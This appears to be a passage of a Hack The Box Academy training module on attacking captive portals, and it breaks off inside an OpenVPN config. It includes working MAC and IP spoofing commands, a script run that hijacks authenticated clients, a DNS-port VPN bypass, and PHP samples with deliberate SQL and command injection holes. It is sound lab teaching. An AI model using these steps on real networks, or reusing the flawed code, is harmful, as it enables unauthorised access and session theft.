<!-- htb-academy-module: 299 -->

# Introduction

---

Captive portals are authentication gateways that control access to a network, commonly used in public Wi-Fi hotspots, corporate environments, and paid Wi-Fi services. These portals ensure that users comply with specific terms before gaining internet access.  When a user connects, their browser is redirected to the captive portal, which may require authentication, agreement to terms, or even payment before granting internet access.

---

## Common Use Cases of Captive Portals:

Captive portals serve as a controlled gateway for users accessing a network. They are widely used in different environments to regulate internet access, enforce policies, and enhance security. Below are some of the most common use cases:

- Public Wi-Fi (Hotels, Airports, Cafes, Shopping Malls) – To control and monitor access.
- Corporate Networks and Enterprises– To enforce access policies.
- Paid Wi-Fi Services – To collect payments before granting internet access.

---

## How Captive Portals Work?

The process typically follows these steps:

#### 1. Connection

When a user connects to a Wi-Fi network, whether open or encrypted, their device requests an IP address from the network's DHCP server. This allows the device to communicate with the local network but not necessarily access the internet.
![Notification: Connected to Wi-Fi network 'HTB-Guest' on desktop with green and blue abstract design.](images/module-299-001.png)

#### 2. Redirection to Captive Portal

Once connected, if the user tries to access any website, their request is intercepted by the network gateway. Instead of reaching the intended site, the network redirects the user to a captive portal page. This is done using DNS hijacking or HTTP interception techniques.

![Login screen for Hack The Box, prompts for username and password to sign in to HTB-Guest.](images/module-299-003.png)

The portal page typically contains a login form, terms of use, or a payment option, depending on the network's requirements.


#### 3. Authentication and User Agreement

At this stage, the user must complete one of the following actions to gain network access:

- Login with credentials – In enterprise or university networks, users may need to enter a username and password.
- Accept terms and conditions – In public Wi-Fi setups, simply agreeing to terms may be sufficient.
- Enter a voucher or access code – Some networks issue temporary access codes to limit usage.
- Payment for access – Paid Wi-Fi services require users to enter payment details before proceeding.


#### 4. Network Access Granted

Once the user has successfully authenticated, the captive portal grants them internet access. This is usually done by updating the firewall rules or inserting the user's MAC address into an allowlist.

![Welcome screen for HTB with abstract green and blue design, text: 'Your gateway to seamless connectivity and endless possibilities.](images/module-299-002.png)

Some networks impose additional restrictions, such as:

- Session time limits – Users may need to reauthenticate after a set duration.
- Bandwidth limitations – Speeds may be throttled to prevent excessive usage.
- Concurrent connection limits – Some networks restrict the number of devices per user.


---

## Attacking Captive Portals: 

While captive portals serve as an access control mechanism for networks, they also introduce several security risks. Attackers can exploit these portals to intercept traffic, steal credentials, or bypass restrictions. Below are some key security concerns:

#### 1. Man-in-the-Middle (MitM) Attacks:

Since users must first connect to an untrusted network before authentication, attackers can position themselves between the user and the legitimate portal to intercept traffic. Common MitM techniques include:


- `ARP Spoofing` – By poisoning the ARP cache, an attacker can intercept and modify network traffic.
- `SSL Stripping/Interception` – If the captive portal forces an HTTPS login page, attackers can downgrade or intercept secure connections and capture credentials in plaintext.


#### 2. Credential Harvesting via Fake Captive Portals:

Attackers can create rogue captive portals that mimic legitimate login pages to steal user credentials. This is especially dangerous in environments where users use the same credentials for enterprise Wi-Fi authentication.

- `Rogue Access Points` – Attackers set up a fake Wi-Fi network with the same SSID as the target network and host a fake captive portal to lure users into connecting. Once a user enters their credentials, the attacker captures them and can use them for unauthorized access to corporate or enterprise networks. Attackers can also use JavaScript keyloggers embedded in fake captive portals to log keystrokes in real-time.


#### 3. Bypass Methods and Evasion Techniques:

Some users attempt to bypass captive portals using various techniques, including:

- `DNS Tunneling` – Encapsulating internet traffic within DNS queries to evade access restrictions.
- `MAC Address Spoofing` – Cloning the MAC address of an already authenticated device to trick the network into granting access.
- `Session Hijacking` – Capturing and reusing authentication cookies or session tokens to bypass login pages.

#### 4. Direct Attacks on Captive Portals

Since captive portals often include login pages and web-based authentication mechanisms, they can be vulnerable to traditional web security threats:

- `Cross-Site Scripting (XSS)` - If the portal does not properly sanitize user input, an attacker can inject malicious JavaScript into the page which can lead to session hijacking, credential theft, or browser-based exploits.
- `File Upload Vulnerabilities` - Some captive portals allow users to upload identification documents or proof of payment. If file type validation or upload directory permissions are not properly enforced, attackers may upload malicious scripts or web shells.
- `Brute Force` - If the captive portal relies on weak authentication (e.g., simple passwords or 4-digit PINs), attackers can automate login attempts to guess credentials. Lack of rate-limiting or account lockout mechanisms makes brute-forcing easier.
- `File Inclusion` - If the captive portal has a file inclusion vulnerability, attackers can read sensitive files from the server.
- `Host Header Manipulation` – Many captive portals rely on the Host header to determine how requests are processed. By modifying this header, we may be able to bypass authentication or gain access to restricted pages. Some portals use weak validation, allowing us to trick the server into thinking we are already authenticated.
- `Command Injection` – If the captive portal executes system commands based on user input (such as verifying MAC addresses or processing login credentials), we can attempt command injection. Exploiting vulnerable parameters may allow us to execute arbitrary system commands, escalate privileges, or completely bypass authentication.
---


Captive portals are essential for securing network access, ensuring compliance, and controlling bandwidth usage. However, they also present opportunities for bypassing techniques, which we will explore in later sections.


# Captive Portal Usage and Lab Setup

---

Captive portals serve as an additional authentication layer for public networks that do not rely on pre-shared keys (PSKs) or other traditional authentication methods. These networks are commonly found in public places such as hotels, airports, and cafes, where authentication may be based on room numbers, email addresses, or temporary access codes.

However, captive portals are inherently less secure than networks using WPA2, WPA3, or WPA-Enterprise, which implement strong encryption and authentication handshakes. The key distinction is that while captive portals may require user credentials (e.g., username and password), authentication is handled at the web application level rather than through a cryptographic handshake, as seen in WPA-based networks.

Some advanced captive portal systems do enhance security by redirecting users to an encrypted network after pre-authentication, but many public implementations remain vulnerable to various attacks.

![Diagram showing network attack flow: Monitor/Deauth (wlan0) and FakeAP (wlan1) to Attacker, leading to Captive Portal, Cred Storage, Web Server, and Validation Script.](images/module-299-004.png)

---

## Understanding Captive Portal Systems

Captive portal implementations can vary significantly, making it essential to understand their core components and how they function. Below is a breakdown of the key elements that make up these systems:

| Component | Description |
| ----------- | ----------- |
|Access Points | These serve as relays for authentication, providing wireless connectivity to client devices. They do not perform authentication themselves but forward traffic to the captive portal system. |
| Captive Portal Web Server |This server acts as the authentication gateway. Until authentication is completed, all traffic is either blocked or redirected (typically to ports 80/443) using routing rules, DNS manipulation, or other methods. |
| Routers | In many setups, the router also functions as the captive portal web server. It bridges the connection to the public internet and ensures that only authenticated users are granted access. |
| Backend Databases/Storage | Authentication data is stored and validated here. This can be a RADIUS server, SQL database, JSON file, or another form of storage. When a user submits credentials, the system checks them against this database before granting access. |

Understanding how these components interact allows us to analyze potential attack vectors and identify weak points in captive portal security.

---

## Traffic Redirection in Captive Portals

Captive portals rely on traffic redirection and blocking to enforce authentication. If unrestricted access were allowed, users would bypass the authentication process entirely. Therefore, controlling traffic flow is a critical aspect of captive portal functionality.

#### Simulating Traffic Redirection in a Captive Portal
To recreate traffic redirection or blocking, we can enable or disable IP forwarding. This determines whether traffic can pass through the network gateway.

Enable IP Forwarding (Allow traffic to cross the bridge):

```shell
sudo echo 1 > /proc/sys/net/ipv4/ip_forward
```

Disable IP Forwarding (Block traffic from crossing the bridge):

```shell
sudo echo 0 > /proc/sys/net/ipv4/ip_forward
```

By manipulating IP forwarding, we can simulate the behavior of captive portals and understand how they control network access. Many systems also use iptables rules, DNS redirection, or DHCP configurations to enforce authentication before granting full network access.

---

## Captive Portal Traffic Control with IPTables

Captive portals manage network access using NAT (Network Address Translation) and iptables rules to control how traffic flows before and after authentication. The redirection process involves prerouting, postrouting, and forwarding to ensure unauthorized users are redirected to the login page.

#### Step 1: NAT Masquerading (Postrouting)

Captive portals use NAT masquerading to allow clients on the LAN to access the public internet through a single IP address:

```shell
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

Here, eth0 is the outgoing interface connecting to the internet.

#### Step 2: Traffic Forwarding

Most captive portals have two network interfaces:

- `eth0` → Connects to the internet
- `eth1` → Connects to the access point (AP)

Traffic from the AP to the internet is allowed using:

```shell
sudo iptables -A FORWARD -i eth1 -o eth0 -j ACCEPT
```

However, unrestricted forwarding would let users bypass the captive portal.

#### Step 3: Blocking Unauthorized Traffic

To enforce authentication, captive portals block all traffic by default. Only authenticated users are allowed through.

#### Step 4: Redirecting HTTP/HTTPS to the Captive Portal
Until authentication is complete, all HTTP (port 80) and HTTPS (port 443) traffic is redirected to the captive portal login page:

```shell
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j DNAT --to-destination 192.168.0.1:80
sudo iptables -t nat -A PREROUTING -p tcp --dport 443 -j DNAT --to-destination 192.168.0.1:80
```

Here, 192.168.0.1:80 is the captive portal web server, which intercepts requests and presents a login page. This approach ensures that only authenticated users gain internet access, enforcing user validation and network control.


---

## Captive Portal Authentication Process

The captive portal web application plays a crucial role in authenticating users before granting them internet access. It verifies user credentials or other identifying information against a backend database and then modifies iptables rules to allow traffic from the authenticated device.

#### 1. User Authentication Inputs

Different captive portals require different forms of authentication:

- Room Number (e.g., in hotels)
- Username and Password (e.g., enterprise networks)
- Session Key (e.g., public Wi-Fi with a "click to accept" login page)

Once submitted, the captive portal validates this information against a backend, such as:

- RADIUS Server (e.g., WPA2-Enterprise networks)
- SQL Databases (e.g., guest authentication)
- Flat JSON/Local Files (e.g., small-scale deployments)


#### 2. Granting Access After Authentication

Upon successful authentication, the captive portal creates rules in iptables to allow the authenticated device access to the network. These rules are typically based on:

- MAC Address
- IP Address (IPv4/IPv6)
- Hostname

If authentication is tied to the MAC address, the following rules allow HTTP/HTTPS traffic:

```shell
sudo iptables -t filter -A FORWARD -m mac --mac-source XX:XX:XX:XX:XX:XX -p tcp --dport 80 -j ACCEPT
sudo iptables -t filter -A FORWARD -m mac --mac-source XX:XX:XX:XX:XX:XX -p tcp --dport 443 -j ACCEPT
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b> Security Concern:</b> MAC addresses can be easily spoofed.
</div>


If authentication is linked to the IPv4 or IPv6 address, the following rules allow traffic:

```shell
# IPv4 Authentication
sudo iptables -t filter -A FORWARD -s 192.168.0.15 -p tcp --dport 80 -j ACCEPT
sudo iptables -t filter -A FORWARD -s 192.168.0.15 -p tcp --dport 443 -j ACCEPT

# IPv6 Authentication
sudo ip6tables -t filter -A FORWARD -s 2001:db8:1234::1/64 -p tcp --dport 80 -j ACCEPT
sudo ip6tables -t filter -A FORWARD -s 2001:db8:1234::1/64 -p tcp --dport 443 -j ACCEPT
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b> Security Concern:</b> IP addresses can be changed or spoofed with proxy/VPN tunnels.
</div>

If authentication is tied to the hostname, a string-matching rule is used:

```shell
sudo iptables -t filter -A FORWARD -m string --string "safehtbclient.local" --algo bm --from 1 -p tcp --dport 80 -j ACCEPT
sudo iptables -t filter -A FORWARD -m string --string "safehtbclient.local" --algo bm --from 1 -p tcp --dport 443 -j ACCEPT
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b> Security Concern:</b> Hostnames can be manipulated, making this method less reliable.
</div>

In many cases, these system commands can be handled by the PHP authentication script, or whatever language the authentication script is written in. We can explore a couple examples of this authentication process.

#### Room Number PHP Verification
```php
<?php
// Retrieve the client's IP address
$ip_address = $_SERVER['REMOTE_ADDR'];

// Lookup the Client's MAC address
$mac_address = shell_exec("arp $ip_address | awk '{print $4}'");

// Get the room number from the form input
$roomnumber = $_POST['roomnumber'];

if (in_array($roomnumber, array('101', '102', '103', '201', '202', '203', '301', '302', '303'))) {
  // Allow Authenticated Client Traffic
  shell_exec("sudo iptables -t filter -A FORWARD -m mac --mac-source  " . $mac_address . " -p tcp --dport 80 -j ACCEPT");
  shell_exec("sudo iptables -t filter -A FORWARD -m mac --mac-source " . $mac_address . " -p tcp --dport 443 -j ACCEPT");
  echo "Thank you and welcome to the HTB Hotel Wireless Network.";
} else {
  // Room does not exist in our system
  echo "Sorry, the room number is not one of ours. Please try again.";
}
```


In this example, the web application retrieves the client's IP address and attempts to determine the corresponding MAC address via an ARP lookup. It then verifies the entered room number against a predefined list of authorized rooms. If the room number is valid, the application dynamically modifies the firewall rules (using iptables) to permit network traffic from the client device. This approach relies on MAC address filtering for authentication, which is inherently weak, as MAC addresses can be easily spoofed.

This example demonstrates MAC address-based authentication, a common approach in many captive portal systems. However, authentication can also be implemented using various backend databases, such as SQL, RADIUS, or JSON-based storage, as well as predefined arrays within the application. While MAC-based authentication provides a straightforward method for controlling network access, it is inherently insecure due to the ease of MAC address spoofing. More robust implementations often integrate additional verification methods, such as username/password authentication, certificate-based authentication, or multi-factor authentication (MFA), to enhance security.


#### Username and Password Verification

```php
<?php
// Retrieve the client's IP address
$ip_address = $_SERVER['REMOTE_ADDR'];

// Lookup the Client's MAC address
$mac_address = shell_exec("arp $ip_address | awk '{print $4}'");

// Get the username and password from the form input
$username = $_POST['username'];
$password = $_POST['password'];

// Connect to the database
$servername = "localhost";
$dbname = "htbDB";
$username = "admin";
$password = "password123";

$conn = new mysqli($servername, $username, $password, $dbname);

// Check connection
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}

// Prepare and execute the SQL query with user input directly in the query string
$query = "SELECT * FROM authenticated_users WHERE username = '$username' AND password = MD5(BASE64('$password'))";
$result = $conn->query($query);

if ($result->num_rows > 0) {
    // Allow Authenticated Client Traffic
    shell_exec("sudo iptables -t filter -A FORWARD -m mac --mac-source  " . $mac_address . " -p tcp --dport 80 -j ACCEPT");
    shell_exec("sudo iptables -t filter -A FORWARD -m mac --mac-source " . $mac_address . " -p tcp --dport 443 -j ACCEPT");
    echo "Thank you and welcome to the HTB Wireless Network, " . $username . ".";
} else {
    // Username and/or password do not exist in our system
    echo "Sorry, your username and/or password do not match our records. Please try again.";
}

$stmt->close();
$conn->close();
```

In this example, users authenticate to the wireless network using a preset username and password, a common approach in guest network captive portals. However, the implementation introduces a critical security flaw: the username and password are passed directly into the SQL query string, making it vulnerable to SQL injection (SQLi).

An attacker could exploit this weakness by injecting specially crafted SQL syntax into the username field, potentially bypassing authentication. This could lead to credential retrieval, allowing attackers to extract stored passwords, decode base64-encoded data, and crack MD5 hashes. Alternatively, an attacker might be able to insert their own account into the database, gaining persistent access.

Ultimately, captive portals function as authentication layers for public networks, but without proper security measures, they can introduce significant vulnerabilities.

--- 

## Lab Setup

In the lab environment, connect to the open Wi-Fi network named `HTB-Guest`.

![Desktop notification: Connected to Wi-Fi 'HTB-Guest' with green and blue abstract background.](images/module-299-005.png)

Once connected, open a browser and visit `http://captive.htb.local` to access the captive portal.

![Login screen for Hack The Box, prompts for username and password to access HTB-Guest.](images/module-299-007.png)

The final objective is to bypass the captive portal using various methods covered in the module and retrieve the flag.

![Message: Internet Access Granted. Congratulations on bypassing the captive portal. Button: Go to Homepage.](images/module-299-006.png)

---

## Final Thoughts

- `MAC-based rules` are easiest to implement but also easiest to spoof.
- `IP-based rules` work but require static IP leases or DHCP reservation.
- `Hostname-based rules` are rarely used due to spoofing risks.


In the next section, we will explore how we can structure our attacks to be more successful, along with some preliminary reconnaissance that we can perform.


# Reconnaissance and Public Networks

---

Before testing a captive portal system, it's essential to first analyze the network itself. A misconfigured or poorly implemented network may allow us to bypass the captive portal entirely, making it unnecessary to test authentication mechanisms directly.

---

## Encrypted vs Unencrypted

Interception techniques vary in effectiveness depending on the layer at which they are applied. Capturing data at the data-link layer instead of the network layer can often determine whether our attack succeeds or fails.

For instance, if we want to check whether a public network is encrypted, we can use airodump-ng while our wireless interface is in monitor mode. This allows us to gather details about the target network’s security configuration.

If the network employs `Opportunistic Wireless Encryption (OWE)`, we may observe the following behavior:

```shell
sudo airodump-ng -c 1 --bssid A6:89:F8:B8:78:DA wlan0mon

CH  1 ][ Elapsed: 18 s ][ 1234-56-78 12:34 ][ WPA handshake: A6:89:F8:B8:78:DA 

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

A6:89:F8:B8:78:DA  -50 100      183      553    0   1   11   WPA3 CCMP   OWE  HTB-Guest     

BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

A6:89:F8:B8:78:DA  3E:C2:CC:02:21:08  -10   11 - 1      1      607  EAPOL
```

On the other hand, if the network is `unencrypted (open)`, we might notice:

```shell
sudo airodump-ng -c 1 --bssid A6:89:F8:B8:78:DA wlan0mon

CH  1 ][ Elapsed: 15 s ][ 1234-56-78 12:34 ][ ]

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

A6:89:F8:B8:78:DA  -50 100      183      553    0   1   11   OPN              HTB-Guest

BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

A6:89:F8:B8:78:DA  3E:C2:CC:02:21:08  -10   11 - 1      1      916
```

When a network uses OWE, passive sniffing becomes significantly more challenging since encryption and session keys are generated per client. This also makes MAC spoofing attacks much harder to execute.

However, OWE does not prevent man-in-the-middle (MITM) attacks, such as evil twin attacks. If we identify an open network, we may be able to intercept traffic directed toward the captive portal. If the portal relies on HTTP instead of HTTPS, capturing login credentials or other transmitted data becomes straightforward. Even in cases where HTTPS is enforced, we can still attempt SSL stripping or other interception techniques to downgrade security and capture sensitive information.

---

## Finding the Gateway and Routes

First, we need to identify the network gateway. We can do this by checking the routing table using the following command:

```shell
route -n

Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
0.0.0.0         192.168.1.1     0.0.0.0         UG    100    0        0 wlan0
192.168.1.1     0.0.0.0         255.255.255.0   U     100    0        0 wlan0
```

Here, the gateway IP address is `192.168.1.1`, which is the device handling traffic for the network. Identifying the gateway is a crucial first step before performing further network analysis or testing. In most cases, the gateway IP will correspond to the captive portal managing network access. If the network allows ICMP traffic, we can use traceroute to analyze how traffic is being handled. Running a traceroute can help us determine whether all traffic is being blocked or redirected or if only specific types of traffic (e.g., HTTP/HTTPS) are affected. This insight can be useful for identifying potential weaknesses or workarounds in the network’s routing policies.

If we are connected to a public network that enforces routing rules via iptables, we may want to determine whether all traffic is being blocked or if only specific ports, such as 80 (HTTP) and 443 (HTTPS), are restricted.

One way to analyze this is by using traceroute techniques.

```shell
traceroute 8.8.8.8

traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.0.1 (192.168.0.1)  0.719 ms  0.668 ms  0.835 ms
 2  192.168.10.1 (192.168.10.1)  24.071 ms  24.061 ms  24.150 ms
 <snip>
 6  * dns.google (8.8.8.8)  17.866 ms *
```

By default, traceroute sends packets to UDP port 33434 and increments the port number with each probe. If we observe responses to our traceroute attempts, it may indicate that ICMP requests are allowed and that the network is forwarding traffic except for specific ports like 80 (HTTP) and 443 (HTTPS) through the bridge.

To confirm this behavior, we can manually specify the destination port in traceroute, allowing us to test whether traffic to restricted ports is being blocked while other traffic is permitted.

```shell
traceroute -p 80 8.8.8.8

traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
1  192.168.0.1 (192.168.0.1)  0.719 ms  0.668 ms  0.835 ms
2  * * *
3  * * *
4  * * *
```

If we observe inconsistent behavior in our tests, it may indicate poor network segmentation. Performing these simple traceroute steps before initiating host discovery can help us identify potential weaknesses while saving time.

This type of segmentation issue is common in many captive portal networks. Some devices, such as Android, use a Captive Portal Detection API to determine whether authentication is required before granting full internet access. For example, Android devices attempt a DNS query to `connectivitycheck.gstatic.com` to check network connectivity. Similarly, Windows devices use `www.msftconnecttest.com/connecttest.txt` to check connectivity and exhibit the same behavior.

Since certain devices need at least partial internet access to function properly on public networks, we may discover alternative routes that allow us to bypass the captive portal entirely. Ultimately, our reconnaissance approach depends on the specific technique we plan to use, and our choice of technique is informed by the results of our reconnaissance. In the following sections, we will explore different methods for testing captive portals and identifying whether they present viable attack vectors.


---

## Checking the Captive Portal Service Versions


In many cases, captive portal servers function more like full-fledged web servers rather than just embedded systems. As a result, they often run a variety of services similar to those found on traditional web servers. By connecting to the target public wireless network and scanning the captive portal web server, we can identify its running services and their versions. This information can help us assess potential vulnerabilities or misconfigurations that may be exploitable.

```shell
sudo nmap -p- -sV 192.168.0.1

Starting Nmap 7.92 ( https://nmap.org ) at xxxx-xx-xx xx:xx xxx
Nmap scan report for example.com (192.168.1.1)
PORT     STATE SERVICE
22/tcp   open  OpenSSH
80/tcp   open  Apache/2.4.29
443/tcp  open  Apache/2.4.29 (Ubuntu)
3306/tcp open  mysql
8080/tcp open  Apache Tomaact/9.0.38
```

In this scenario, if we successfully intercept or inject traffic, we may be able to validate usernames against the OpenSSH service, depending on its version. In some cases, this could even lead to hijacking the server entirely. Beyond interception, thorough reconnaissance is essential. We should research each identified service version and consider web fuzzing to uncover potential vulnerabilities. For instance, if we fuzz port 80 and discover CGI scripts, there may be an opportunity to achieve remote code execution (RCE).

Careful enumeration and testing can reveal weaknesses that might not be immediately obvious, making them valuable steps in assessing the security posture of a target.


# MAC Address Spoofing

---

If a captive portal relies on MAC address lists for post-authentication access control, a common attack vector is `MAC spoofing`. By impersonating an authenticated client, we may be able to bypass the captive portal's restrictions entirely. This classic bypass technique remains effective against many networks, though some have implemented countermeasures to mitigate it.


![Diagram of MAC Spoofing: Top shows attacker with unrecognized MAC address blocked from target network. Bottom shows attacker using MAC changer to spoof recognized MAC address, gaining access to target network.](images/module-299-009.png)

---

### Connecting to Wi-Fi Network

We start by connecting to the `HTB-Guest` network

![Notification: Connected to Wi-Fi 'HTB-Guest' on desktop with abstract green and blue design.](images/module-299-008.png)

Once we connect to the Wi-Fi network, navigating to `captive.htb.local` in a browser will present us with a login prompt.

![Login screen for Hack The Box, prompts for username and password to access HTB-Guest.](images/module-299-010.png)

---

### Attacking Manually

We aim to perform an external scan using `airodump-ng`, as this approach generates significantly less noise within the network compared to an `Nmap` scan, which will be conducted later.

Since we require monitor mode, we will run airmon-ng on our `wlan1` interface.

```shell
airmon-ng start wlan1

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    178 avahi-daemon
    192 wpa_supplicant
    197 avahi-daemon
    208 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
phy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy2]wlan1 on [phy2]wlan1mon)
		(mac80211 station mode vif disabled for [phy2]wlan1)
```

With monitor mode enabled, we now use `airodump-ng` to scan the network for available Wi-Fi access points and connected clients. This helps us identify the `MAC addresses` of clients connected to the target AP, allowing our attack on targeted devices within the network.

```shell
sudo airodump-ng -c 1 --bssid B4:5C:B0:E8:FC:EB wlan1mon

CH  1 ][ Elapsed: 15 s ][ 1234-56-78 12:34 ][ ]

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

B4:5C:B0:E8:FC:EB  -50 100      183      553    0   1   11   OPN              HTB-Guest

BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

B4:5C:B0:E8:FC:EB  3E:C2:CC:02:21:08  -42   24 - 36 27 3022
B4:5C:B0:E8:FC:EB  00:2f:fc:67:8a:5d  -56   36 - 48 12 1289
B4:5C:B0:E8:FC:EB  a5:5b:e6:8c:aa:9f  -16   11 - 54 6 700
B4:5C:B0:E8:FC:EB  d0:5d:8d:13:08:f7  -70   11 - 11 2 63
B4:5C:B0:E8:FC:EB  68:1b:64:41:9f:16  -61   11 - 18 5 583
B4:5C:B0:E8:FC:EB  58:1b:6f:99:28:ee  -29   36 - 54 8 910
B4:5C:B0:E8:FC:EB  c8:96:f6:22:9a:bf  -73   11 - 36 3 255
B4:5C:B0:E8:FC:EB  e4:28:4b:41:3e:3d  -52   24 - 48 7 759
B4:5C:B0:E8:FC:EB  80:6c:b7:ea:3d:8a  -26   54 - 54 4 441
B4:5C:B0:E8:FC:EB  90:53:22:15:e6:71  -62   11 - 18 2 159
B4:5C:B0:E8:FC:EB  5c:1a:cf:b5:8f:cc  -18   11 - 18 9 1031
```

After compiling a list of MAC addresses from connected clients, the next step is to identify their corresponding `IP addresses`. This can be achieved using the nmap command and filtering the results with `awk`.

```shell
sudo nmap -v -n -sn  192.168.0.1/24  | awk '/is up/ {print up}; {gsub (/\(|\)/,""); up = $NF}/MAC Address:/{print " => "$3;}'

192.168.0.1
 => 52:CD:8C:79:AD:87
192.168.0.58
 => 80:6c:b7:ea:3d:8a
192.168.0.59
 => 90:53:22:15:e6:71
192.168.0.60
 => 5c:1a:cf:b5:8f:cc
```

Having identified a target client to impersonate, we can now proceed with MAC address spoofing. By changing our MAC address to match the selected client's MAC, we can potentially bypass the captive portal as an authenticated device (assuming the client already has an active session within the Wi-Fi network).

To do this on a Linux system, we first take the network interface down, change the MAC address to match with the selected client, and then bring it back up:

```shell
sudo ifconfig wlan0 down
sudo macchanger -m 5c:1a:cf:b5:8f:cc wlan0
sudo ifconfig wlan0 up
```

After successfully spoofing the target client's MAC address, we must also spoof their IP address and configure the correct default gateway to ensure network connectivity.

```shell
sudo ifconfig wlan0 192.168.0.60 netmask 255.255.255.0
sudo route add default via 192.168.0.1
```

We check if we can now communicate as the spoofed client:

![Welcome screen for HTB with text: 'Your gateway to seamless connectivity and endless possibilities,' featuring abstract green and blue design.](images/module-299-011.png)

---

### Automating the Attack

To automate this attack, we can use the [hack-captive](https://raw.githubusercontent.com/crishoj/hack-captive-portals/refs/heads/master/hack-captive.sh) script. In the lab environment, script is available in the Desktop folder. This script automates the process of identifying authenticated clients, extracting their MAC and IP addresses, and spoofing them to bypass captive portals.

We start by cloning the tool from GitHub, ensuring that `sipcalc` and `nmap` are installed, and updating the permissions on our bash script to make it executable.

```shell
sudo apt -y install sipcalc nmap
git clone https://github.com/crishoj/hack-captive-portals
cd hack-captive-portals
sudo chmod u+x hack-captive.sh
```

Once we are connected to the Wi-Fi network, we can launch our MAC/IP spoofing attack.

```shell
sudo bash hack-captive.sh

Exploring network in "HTB-Guest" Wi-Fi hotspot
Looking for active hosts in 192.168.0.0/24. Please wait.
Trying to hijack 192.168.0.2 - a5:5b:e6:8c:aa:9f
Trying to hijack 192.168.0.12 - 5c:1a:cf:b5:8f:cc
Trying to hijack 192.168.0.53 - d0:5d:8d:13:08:f7
Trying to hijack 192.168.0.69 - 68:1b:64:41:9f:16
Trying to hijack 192.168.0.72 - 58:1b:6f:99:28:ee
Trying to hijack 192.168.0.118 - c8:96:f6:22:9a:bf
Trying to hijack 192.168.0.128 - e4:28:4b:41:3e:3d
Trying to hijack 192.168.0.165 - 80:6c:b7:ea:3d:8a
Trying to hijack 192.168.0.177 - 90:53:22:15:e6:71
Trying to hijack 192.168.0.178 - 00:2f:fc:67:8a:5d
Pwned! Now you can surf the Internet!
```

When the attack is complete, we can revisit the captive portal to check if we have successfully gained access to the network. If the MAC spoofing was successful, we should now be authenticated without needing to enter credentials.

![HTB welcome screen with text: 'Your gateway to seamless connectivity and endless possibilities,' featuring abstract design.](images/module-299-012.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"> When spoofing a MAC address, collisions at the data-link layer are common. These occur when both the legitimate client and the spoofed device attempt to use the same MAC address on the same network segment. To successfully complete the lab, it is crucial to quickly perform a hard refresh of the captive portal page using <code>Ctrl+Shift+R</code> to capture the flag. Due to the collision events, maintaining a stable connection for an extended period will not be possible.</p>
    </div>
</div>


# VPN Bypasses

---

In some cases, a captive portal can be bypassed through UDP port 53. While this method is not always effective, it works when port 53 is left open for DNS queries. This is often necessary for resolving connectivity check domains. For example, Android devices attempt to verify internet access by reaching `connectivitycheck.gstatic.com`, and if unsuccessful, they prompt users to sign in to the network. Similarly, Windows devices use `www.msftconnecttest.com/connecttest.txt` to check connectivity and exhibit the same behavior. Leaving UDP port 53 open can also be beneficial in networks with a local domain controller. If the captive portal server uses a domain name like `hackthebox.com`, client devices must resolve it locally, requiring access to port 53. While these are common scenarios, there are various other cases where DNS resolution plays a role in captive portal behavior.

![Diagram of network flow: Wireless user connects to AP, interacts with Captive Portal, then accesses VPN and Internet.](images/module-299-013.png)

---

### Verifying DNS Traffic Flow

To verify whether UDP port 53 is allowed, we can use the dig utility. This helps determine if our DNS requests are being forwarded or blocked. By performing a DNS query with dig, we can check whether the request receives a valid response or times out, indicating that the port is restricted.

```shell
dig hackthebox.com +short

109.176.239.71
109.176.239.70
```

We can run the utility again with a different public domain and compare the results.

```shell
dig academy.hackthebox.com +short

104.18.21.126
104.18.20.126
```

If both DNS requests resolve to a private IP address, such as 192.168.0.1, it indicates that the captive portal is intercepting all traffic and handling DNS resolution through its web server or router. This setup forces users to authenticate before granting full internet access. However, if the responses return different IP addresses, it suggests that DNS queries are not fully intercepted. In this case, it may be possible to establish a VPN connection to bypass the captive portal.


We should also use nmap to scan the network gateway and check if UDP port 53 is open. This helps determine whether DNS queries can be sent directly, which could be useful for bypassing a captive portal. Running the following command would allow us to check if the port is accessible.


```shell
nmap -sU -sV -p 53  192.168.0.1

Starting Nmap 7.80 ( https://nmap.org ) at 2025-02-28 22:21 UTC
Nmap scan report for captive.htb.local (192.168.0.1)
Host is up (0.00014s latency).

PORT   STATE SERVICE VERSION
53/udp open  domain  dnsmasq 2.90
MAC Address: 52:CD:8C:79:AD:87 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 1.08 seconds
```

Breakdown of Flags:

- `-sU` → Scans for open UDP ports.
- `-sV` → Enables version detection, identifying the exact service running on the port.
- `-p 53` → Scans port 53, which is typically used for DNS (Domain Name System).


Having confirmed that UDP port 53 is open, we can attempt to tunnel our traffic through it to access the internet.

---

# Performing the Attack

![Login screen for Hack The Box, prompts for username and password to access HTB-Guest.](images/module-299-014.png)

If we have an OpenVPN server accessible over the public internet, we may be able to configure the OpenVPN client to establish a connection using UDP port 53. Since many VPN connections prefer UDP for better performance over TCP, this could allow us to bypass the captive portal.

We can use an .ovpn configuration file with the following contents:

```config
client
dev tun
proto udp
remote 10.0.3.9 53
resolv-retry infinite
nobind
